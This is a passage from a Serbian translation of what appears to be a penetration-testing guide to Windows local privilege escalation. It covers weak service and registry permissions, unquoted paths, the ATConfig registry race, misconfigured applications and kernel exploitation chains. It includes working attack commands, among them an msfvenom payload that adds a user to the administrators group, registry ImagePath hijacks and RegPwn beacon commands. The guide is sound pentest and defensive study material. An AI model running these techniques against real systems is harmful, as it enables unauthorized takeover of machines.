- **WRITE_OWNER**: Omogućava preuzimanje vlasništva i izmenu dozvola.
- **GENERIC_WRITE**: Nasleđuje mogućnost izmene konfiguracija servisa.
- **GENERIC_ALL**: Takođe nasleđuje mogućnost izmene konfiguracija servisa.

Za otkrivanje i iskorišćavanje ove ranjivosti može se koristiti _exploit/windows/local/service_permissions_ .

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Slabe dozvole za binarne datoteke servisa

Ako se servis izvršava kao **`LocalSystem`**, **`LocalService`**, **`NetworkService`** ili kao privilegovani domenski nalog, ali **korisnici sa niskim privilegijama mogu da menjaju izvršnu datoteku servisa ili njenu nadređenu fasciklu**, servis se često može preoteti tako što se **zameni binarna datoteka i servis ponovo pokrene**.

**Proverite da li možete da izmenite binarnu datoteku koju izvršava servis** ili da li imate **dozvole za upisivanje u fasciklu** u kojoj se binarna datoteka nalazi ([**otimanje DLL-a**](dll-hijacking/index.html)).\
Možete da dobijete putanju do svake binarne datoteke koju servis izvršava pomoću **wmic** (ne iz fascikle system32), a zatim proverite svoje dozvole pomoću **icacls**:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Možete da koristite i **sc** i **icacls**:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Potražite opasne ACL-ove dodeljene grupama **`Everyone`**, **`BUILTIN\Users`** ili **`Authenticated Users`**, naročito **`(F)`**, **`(M)`**, ili **`(W)`** над извршном датотеком сервиса или фасциклом у којој се она налази. Praktičan tok zloupotrebe:<sup>[[27]](#references)</sup>

1. Potvrdite nalog servisa i putanju do izvršne datoteke pomoću `sc qc <service_name>`.
2. Potvrdite da je u binarnu datoteku moguće upisivati pomoću `icacls <path>`.
3. Zamenite binarnu datoteku servisa korisnim sadržajem ili ispravnom zlonamernom binarnom datotekom servisa.
4. Ponovo pokrenite servis pomoću `sc stop <service_name> && sc start <service_name>` (ili sačekajte ponovno pokretanje sistema ili okidač servisa).

Korisne automatizovane provere:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Ako servis ne dozvoljava običnom korisniku da ga ponovo pokrene, proverite da li se automatski pokreće pri podizanju sistema, da li radnja pri grešci ponovo pokreće servis ili može li ga aplikacija koja ga koristi posredno aktivirati.

Покренути процес и даље може да закључава EXE сервис који се може уписивати. Ако **сервис .NET Framework-а** има суседну датотеку `<service>.exe.config` у коју може да се уписује, неисправна конфигурација може да доведе до отказивања CLR-а при следећем поновном покретању, чиме се ослобађа EXE пре покретања функције `Main()`. Када се процес заврши, бинарна датотека може да се замени; извршавање и даље зависи од накнадног покретања сервиса. Ово је алтернатива за [отмицу конфигурације AppDomainManager-а](dll-hijacking/index.html), која користи конфигурациону датотеку у коју може да се уписује, а да се EXE не замени. За замену бинарне датотеке потребан је и приступ за упис у EXE, а замена којом се управља захтева исправну конфигурацију да би се покренула.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Dozvole za izmenu registra servisa

Proverite da li možete da izmenite neki ključ registra servisa.\
Svoje **dozvole** nad **ključem registra** servisa možete da **proverite** ovako:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Prvobitna provera dozvola navedena je ovako:

Treba proveriti da li grupe **Authenticated Users** ili **NT AUTHORITY\INTERACTIVE** imaju dozvole `FullControl`. Ako ih imaju, moguće je izmeniti binarnu datoteku koju servis izvršava.

Proverite da li **Authenticated Users** ili **NT AUTHORITY\INTERACTIVE** imaju dozvole za upis u registru za određeni ključ servisa. Sama ACL stavka ne dokazuje efektivni pristup: bitne su stavke zabrane, trenutni token i nasleđene dozvole. Prava nad ključem registratora odvojena su od prava nad objektom servisa `SERVICE_CHANGE_CONFIG` i `SERVICE_START`. Za eskalaciju su potrebni i upotrebljivo polje konfiguracije servisa, način za njegovo pokretanje i identitet servisa sa većim privilegijama. Pogledajte Microsoftove reference za [prava nad ključevima registratora](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) i [prava pristupa servisima](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Da biste promenili putanju izvršne datoteke:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Utrka uslova između simboličke veze registratora i proizvoljnog upisa vrednosti HKLM (ATConfig)

Neke funkcije pristupačnosti operativnog sistema Windows kreiraju korisničke ključeve **ATConfig** koje kasnije proces **SYSTEM** kopira u ključ sesije HKLM. **Utrka uslova sa simboličkom vezom** u registratoru može da preusmeri taj upis sa privilegijama na **bilo koju putanju HKLM**, omogućavajući proizvoljan **upis vrednosti** u HKLM.<sup>[[18]](#references)</sup>

Lokacije ključeva (primer: tastatura na ekranu `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` navodi instalirane funkcije pristupačnosti.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` čuva konfiguraciju koju kontroliše korisnik.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` se kreira tokom prijave ili prelaska na bezbednu radnu površinu i korisnik može da ga menja.

Tok zloupotrebe (CVE-2026-24291 / ATConfig):

1. Popunite vrednost **HKCU ATConfig** koju želite da upiše SYSTEM.
2. Pokrenite kopiranje na bezbednu radnu površinu (npr. **LockWorkstation**), čime se pokreće tok AT posrednika.
3. **Dobijte trku** postavljanjem **oplock** zaključavanja na `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; kada se oplock aktivira, zamenite ključ **HKLM Session ATConfig** vezom **registratora** ka zaštićenom cilju HKLM.
4. SYSTEM upisuje vrednost koju je odabrao napadač na preusmerenu putanju HKLM.

Kada dobijete mogućnost proizvoljnog upisa vrednosti u HKLM, pređite na LPE tako što ćete prepisati vrednosti konfiguracije servisa:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/komandna linija)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Izaberite servis koji običan korisnik može da pokrene (npr. **`msiserver`**) i pokrenite ga nakon upisa. **Napomena:** implementacija javno dostupnog eksploita u sklopu trke **zaključava radnu stanicu** .

Primeri alata (RegPwn BOF / samostalni alat):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Dozvole AppendData/AddSubdirectory za ključeve registratora servisa

Ако имате ову дозволу над регистром, то значи да **можете да креирате подрегистре унутар њега**. Код Windows услуга, то је **довољно за извршавање произвољног кода:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Путање до услуга без наводника

Ако путања до извршне датотеке није под наводницима, Windows ће покушати да изврши сваки део путање који се завршава размаком.

На пример, за путању `C:\Program Files\Some Folder\Service.exe`, Windows ће покушати да изврши:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Излистајте све путање до услуга без наводника, изузимајући оне које припадају уграђеним Windows услугама:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Ову рањивост можете да откријете и искористите** помоћу Metasploit-а: `exploit/windows/local/trusted\_service\_path` Помоћу Metasploit-а можете ручно да направите бинарну датотеку услуге:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Радње опоравка

Windows омогућава корисницима да одреде радње које ће се предузети ако услуга откаже. Ова функција може да се подеси тако да упућује на бинарну датотеку. Ако ту датотеку можете да замените, можда је могуће ескалирати привилегије. Више детаља можете да пронађете у [званичној документацији](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Циљне скрипте заказаних задатака

За омогућен задатак који покреће `cmd.exe /c` са датотеком `.bat` или `.cmd`, проверите скрипту наведену у **аргументима радње** , као и `cmd.exe`. Исто важи и за експлицитни аргумент датотеке интерпретатора, као што је PowerShell-ов `-File`. Ако заказана batch датотека садржи дословни позив PowerShell-а са опцијом `-File`, проверите и ACL те наведене скрипте; променљиве, услови и повезивање команди у љусци захтевају ручно праћење. Скрипта или надређени директоријум у који позивалац може да уписује представљају могући пут до извршавања у контексту другог налога само ако се конфигурисани принципал задатка разликује од позиваоца и задатак заиста стигне до те радње. ACL који дозвољава само додавање садржаја може бити важан за скрипте, али ранији `exit` или други ток управљања може да спречи извршавање додатих редова. Пре него што тврдите да је могућа ескалација, проверите ефективне ACL дозволе, [контекст извршавања задатка](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), радни директоријум, окидач и смернице за контролу апликација. Приликом пописа немојте мењати скрипту нити покретати задатак.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Именовани токови у доступним датотекама

На NTFS систему, читљива датотека може да има именовани ток `:$DATA` чији се садржај не приказује у уобичајеном попису директоријума. За мали, релевантан скуп доступних резервних копија или конфигурационих датотека, пре отварања садржаја проверите **називе и величине** токова; Windows их приказује помоћу [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), а PowerShell помоћу [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Назив тока који наговештава да садржи тајну само је назнака. Проверите ефективне дозволе за читање датотеке, подршку система датотека за токове, да ли ток садржи употребљиве акредитиве и на који налог се они заправо аутентификују. Избегавајте рекурзивно скенирање токова и исписивање њиховог садржаја током уобичајеног пописа.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Помоћни улази за Windows Driver Kit покренути заказаним задатком

Опциони Windows Driver Kit садржи `StandaloneRunner.exe`, који може да користи `command.txt`, `reboot.rsf` и пројектну датотеку `working\rsf.rsf` из директоријума за покретање. Заказани задатак или услуга који покрећу овај помоћни програм са привилегованим налогом могу да претворе приступ писања са ниским привилегијама тим улазима у извршавање команди у контексту тог налога, чак и када је сама извршна датотека помоћног програма заштићена. Потврдите да постоји привилеговани потрошач и да се **обе** пратеће датотеке могу креирати или мењати; само проналажење помоћног програма није довољно.

Код заказаног задатка проверите [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) у његовој радњи и ACL-ове за обе путање пратећих датотека. Ако задатак не наводи радни директоријум, директоријум извршне датотеке је само траг који треба проверити, а не доказ о томе одакле задатак чита улазе. Мора бити испуњен и предуслов који се односи на пројектну радну датотеку. Проверите стварни налог извршиоца задатка уместо да претпоставите да се покреће као SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Апликације

### <span class="translation-source-anchor" id="installed-applications"></span>Инсталиране апликације

Проверите **дозволе за бинарне датотеке** (можда можете да препишете неку и ескалирате привилегије) и за **директоријуме** ([отмица DLL-а](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Путања за поправку Checkmk Windows агента

[CVE-2024-0670](https://checkmk.com/werk/16361) утиче на старије Checkmk Windows агенте који су уписивали командне датотеке у `C:\Windows\Temp`, а затим покретали претходно постојећу датотеку заштићену од уписивања када замена не би успела. Добављач је исправио проблем у верзијама 2.1.0p40, 2.2.0p23, 2.3.0b1 и 2.4.0b1. Проверите целу инсталирану закрпу и да ли се може покренути операција погођеног агента; ознака која наводи само грану, као што је `2.1`, не може да потврди изложеност. Приликом набрајања можете проверити верзију, стање услуге и дозволе за Temp без креирања датотека или покретања команди агента.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Преглед услуге ADSelfService Plus SAML

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) је погађао верзију ADSelfService Plus 6210 и старије; добављач је исправио проблем у верзији 6211. Релевантан је само ако је SAML SSO **омогућен или је раније био омогућен** . Зато су ставка инсталираног производа или путања услуге само трагови, а не коначна оцена рањивости: потврдите тачну верзију, историју SAML конфигурације, мрежну доступност услуге и налог под којим се покреће. Извршавање кода преко услуге наслеђује привилегије тог налога; извршавање као SYSTEM захтева инстанцу покренуту под налогом SYSTEM. Доступна датотека `OfflineBackup_*.ezip` у директоријуму Backup производа представља засебан траг о шифрованој резервној копији, а не доказ о употребљивој акредитиви или о овој SAML рањивости. Забележите њену путању и права приступа, али је немојте распакивати током рутинског набрајања.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Границе контролера Jenkins-а и налога домена

На Windows контролеру Jenkins-а разликујте дозволу за креирање или конфигурисање задатка од дозволе за његово покретање: [Jenkins их документује као засебна права `Job/Create`, `Job/Configure` и `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Konfigurisani raspored ili udaljeni okidač mogu omogućiti drugi način pokretanja izgradnje, ali potvrdite da je omogućen i da se izgradnja zaista pokreće. Izvršavanje se odvija pod identitetom kontrolera ili izabranog agenta, a sačuvani akreditiv može da se koristi samo ako posao može da pristupi njegovom opsegu. Zasebno proverite pristup metapodacima u `JENKINS_HOME`: Jenkins čuva akreditive i ključeve za šifrovanje u `credentials.xml`, `secrets/hudson.util.Secret` i `secrets/master.key` ([Jenkinsovo skladište tajni](https://www.jenkins.io/doc/developer/security/secrets/)). Samo njihovo prisustvo ne otkriva lozinku; proverite **pristup čitanja neophodnim datotekama** i zaseban put za ponovnu upotrebu naloga, a da tajne ne ispisujete u deljenom izlazu. Ako taj nalog ima pravo upisivanja u `scriptPath` objekta AD korisnika, potvrdite da je putanja skripte upisiva i da postoji stvarna prijava ili zakazani potrošač koji se izvršava kao ciljni korisnik pre nego što to smatrate izvršavanjem u ime drugog korisnika. Svaka dalja kontrola grupa zahteva zasebnu proveru efektivnih AD prava.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Identitet samostalno hostovanog agenta Azure Pipelines

Za projekat na Azure DevOps Serveru ili Azure Pipelinesu, razlikujte dozvolu za **kreiranje ili uređivanje** pipeline-a od dozvole za njegovo **stavljanje u red čekanja** i korišćenje izabranog skupa agenata; [Microsoft dokumentuje dozvole za pipeline](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) i [ovlašćivanje skupa agenata](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) odvojeno. Ako nalog sa nižim privilegijama može da pošalje korak skripte i pokrene taj pipeline na samostalno hostovanom Windows agentu, korak se izvršava kao [konfigurisani nalog operativnog sistema agenta](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Pre nego što tvrdite da dolazi do prelaska na drugog korisnika ili SYSTEM, proverite tačan pipeline, ograničenja grana/resursa, ovlašćeni skup agenata, pokretljiv posao i identitet servisnog naloga agenta. Instalirani agent, uloga u projektu ili sam upis u repozitorijum samo su naznake; tokom pasivnog popisivanja pregledajte dozvole i lokalne metapodatke servisa, bez pokretanja izgradnje.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Akreditivi za Microsoft Entra Connect Sync

[Microsoft pravi razliku](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) između **servisnog naloga ADSync**, koji pokreće servis za sinhronizaciju i pristupa njegovoj SQL bazi podataka, i **naloga konektora AD DS**, čije dozvole u direktorijumu zavise od konfigurisаних funkcija sinhronizacije. Akreditivi konektora čuvaju se šifrovani u toj bazi podataka, a ključni materijal je [zaštićen pomoću DPAPI-ja pod servisnim nalogom ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Samo instaliran servis za sinhronizaciju, grupa čiji naziv zvuči kao lokalni administrator ili vidljivost baze podataka ne dokazuju da postoje akreditivi koje je moguće dešifrovati niti eskalacija u domenu. Zasebno pregledajte stvarna prava čitanja baze podataka, pristup servisnom nalogu/ključu, raspored instalacije i SQL-a, konfigurisani идентитет конектора и ефективне AD привилегије тог идентитета. Уобичајено пописивање треба да прикаже само метаподатке о сервисима и приступу, а не да испитује или исписује сачуване тајне.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Дозволе за DLL-ове за подршку управљачког програма штампача

Инсталирани управљачки програм штампача може да чува DLL-ове за подршку у директоријуму `C:\ProgramData` и да их учитава у привилегованијем процесу за штампање. Прегледајте тачан директоријум управљачког програма и ACL-ове DLL-ова, укључујући надређене директоријуме и тачке за поновну анализу, чак и ако је пописивање штампача путем WMI-ја забрањено. За [проблем са управљачким програмом штампача Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1), пријављена путања је била `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [првобитно објављено откриће](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) описује учитавање DLL-ова процесом `PrintIsolationHost.exe`. ACL dozvola za upis samo je povod za dalju proveru: proverite efektivni pristup za upis nakon pravila zabrane, da li je odgovarajući upravljački program instaliran i učitava datoteku pod privilegovanim identitetom, kao i da li je proizvođač ispravio instalaciju ažuriranim upravljačkim programom ili bezbednosnim programom. Nemojte zaključivati da postoji ranjivost samo na osnovu naziva direktorijuma ili verzije upravljačkog programa.

### <span class="translation-source-anchor" id="write-permissions"></span>Dozvole za upis

Proverite da li možete da izmenite neku konfiguracionu datoteku kako biste pročitali neku posebnu datoteku ili da li možete da izmenite binarnu datoteku koju će pokrenuti administratorski nalog (schedtasks).

Slabe dozvole za fascikle/datoteke na sistemu možete pronaći ovako:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Postojanost/pokretanje pomoću automatskog učitavanja dodataka za Notepad++

Notepad++ automatski učitava sve DLL-ove dodataka iz svojih potfascikli `plugins`. Ako postoji instalacija za prenosivu upotrebu/kopija u koju može da se upisuje, ubacivanje zlonamernog dodatka omogućava automatsko izvršavanje koda unutar `notepad++.exe` pri svakom pokretanju (uključujući iz `DllMain` i povratnih poziva dodataka).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Pokretanje pri startovanju

**Proverite da li možete da prepišete neki ključ registratora ili binarnu datoteku koju će pokrenuti drugi korisnik.**\
**Pročitajte** **sledeću stranicu** da biste saznali više o zanimljivim **lokacijama za automatsko pokretanje radi eskalacije privilegija**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Upravljački programi

Za primitivne operacije oštećenja memorije u upravljačkim programima i njihovu upotrebu nakon primitivne operacije, počnite od [indeksa istraživanja Windows jezgra](../../binary-exploitation/windows-kernel-exploitation/README.md). Trke pri operacijama nad datotekama i greške u proverama pristupa ostaju povezane ispod.

Potražite moguće **sumnjive/ranjive upravljačke programe nezavisnih proizvođača** .

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Ako upravljački program omogućava proizvoljno čitanje/upisivanje u jezgro (što je čest slučaj kod loše projektovanih IOCTL rukovalaca), možete da eskalirate privilegije direktnim preuzimanjem SYSTEM tokena iz memorije jezgra.<sup>[[13]](#references)</sup> Pogledajte tehniku korak po korak ovde:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Povezani materijali o iskorišćavanju ranjivosti Windows jezgra:

Za slučaj bafera u kružnom toku u režimu jezgra sa registrima za čitanje/upis koje može da menja korisnik, pogledajte [varijantu sa USB MIDI petljanjem strimovanog toka](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Kod grešaka usled trke u kojima ranjivi poziv otvara putanju Object Manager-a pod kontrolom napadača, namerno usporavanje pretrage (pomoću komponenti maksimalne dužine ili dubokih lanaca direktorijuma) može da produži vremenski prozor sa mikrosekundi na desetine mikrosekundi:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>UAF u bezbednom redu za otkazivanje, otkrivanje podataka iz paged pool-a i preusmeravanja preko I/O ring-a

Neki lanci LPE napada na Windows jezgro mogu se sastaviti od dve pojedinačno slabe greške: **trke u životnom veku bezbednog reda za otkazivanje** koja oslobađa zahtev/CBD dok je zaključavanje reda i dalje zauzeto, i **otkrivanja podataka usled otpuštanja zaključavanja pre kopiranja** koje otkriva oslobođenu alokaciju iz paged pool-a tokom `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Beleške o reviziji i iskorišćavanju ranjivosti:

- **Oslobađanje podataka dok je zaključavanje zauzeto, pa naknadno otkazivanje**: potražite putanju uspešnog izvršavanja koja radi **Acquire -> CompleteRequest/free -> Release** , dok putanja otkazivanja radi **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Ako putanja uspešnog izvršavanja stigne do `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` pre otpuštanja zaključavanja CBDQ/CSQ, nit koja čeka u `NtCancelIoFileEx -> IopCsqCancelRoutine` može kasnije da nastavi i prosledi oslobođeni `PFLT_CALLBACK_DATA` nazad povratnom pozivu upravljačkog programa za uklanjanje.
- **Ponovo zauzmite oslobođeni objekat reda** alokacijom iz paged pool-a iste veličine, čiji sadržaj kontroliše napadač. Unosi reda podataka u `NPFS` su korisni jer se mogu kontrolisati i sadržaj i veličina, a kasnije ih možete ispitati operacijama čitanja/pregleda cevi. Ako oslobođeni objekat sadrži veze liste, prepišite ih **cikličnom listom lažnih čvorova zahteva u korisničkoj memoriji** kako bi upravljački program više puta obrađivao strukture zahteva koje definiše napadač, umesto da se zaustavi na početku prvobitne liste.
- **Unapredite predvidiv upis**: ako lažni zahtev preusmeri pokazivač na ugnježdeni kontekst koji se koristi za upise u okviru vođenja evidencije (vremenske oznake / QPC / polja uz broj referenci), možda ćete dobiti upis u jezgro kod kog **možete da kontrolišete adresu, ali ne i vrednost** . U tom slučaju ciljajte polje **length/size** objekta iz pool-a popunjenog raspršivanjem, umesto konačnog pokazivača na kod/podatke, a zatim nabrajajte raspršene objekte dok oštećeni objekat ne omogući **čitanje van granica iz paged pool-a**.
- **Obrazac ranjivosti na trku koji omogućava otkrivanje podataka**: svaki sistemski poziv koji radi `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` snažan je kandidat. Pouzdanost se povećava kada napadač može da poveća veličinu kopiranog bafera (na primer dodavanjem mnogo stavki liste/resursa koje povećavaju konačnu veličinu alokacije serijalizatora), jer duže kopiranje produžava vremenski prozor za zamenu, a da pritom ne mora nužno da sruši sistem.
- **Ciljevi za dopunu bogati pokazivačima**: Windows nizovi registrovanih bafera za **I/O ring** odlični su ciljevi za otkrivanje podataka, jer se veličina njihovog paged pool-a kontroliše iz korisničkog prostora (`8 * regBufferCnt`), a svaki element je pokazivač u kernelu na `_IOP_MC_BUFFER_ENTRY`. Procureli niz iskoristite da pronađete okolni `IORING_OBJECT`, a zatim oštetite **`RegBuffers`** i **`RegBuffersCount`** tako da naredne operacije I/O ring-a koriste unose koje je falsifikovao napadač i omoguće proizvoljno čitanje/pisanje u kernelu. Ako vam jedino dostupno pisanje daje stabilan bajt (na primer iz `KUSER_SHARED_DATA+0x14`), upotrebite **preklapajuća neporavnata pisanja** da biste napravili korisnički pokazivač sastavljen od ponovljenih bajtova, kao što je `0x0101010101010101`, i mapirali ga pomoću `VirtualAlloc`, pa tamo smestite falsifikovani niz registrovanih bafera.<sup>[[30]](#references)</sup>

Korisni pokazatelji za otklanjanje grešaka:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Kada oštećeni I/O ring omogući proizvoljno čitanje/pisanje u kernelu, preuzmite SYSTEM token standardnim postupkom nakon dobijanja primitiva:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Primitivi za oštećenje memorije košnice registra

Savremene ranjivosti košnice registra omogućavaju pripremu determinističkih rasporeda memorije, zloupotrebu upisivih podključeva HKLM/HKU i pretvaranje oštećenja metapodataka u prekoračenja paged pool-a kernela, bez prilagođenog upravljačkog programa. Ovde saznajte ceo postupak:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Zabuna tipa u direktnom režimu `RtlQueryRegistryValues` izazvana putanjama pod kontrolom napadača

Neki upravljački programi prihvataju putanju registra iz korisničkog prostora, proveravaju samo da li je ispravan UTF-16 niz, a zatim pozivaju `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` sa oznakom `RTL_QUERY_REGISTRY_DIRECT` i upisuju rezultat u skalar na steku, kao što je `int readValue`. Ako nedostaje `RTL_QUERY_REGISTRY_TYPECHECK`, `EntryContext` se tumači prema **stvarnom** tipu registra, a ne tipu koji je programer očekivao.

To stvara dva korisna primitiva:<sup>[[24]](#references)[[25]](#references)</sup>

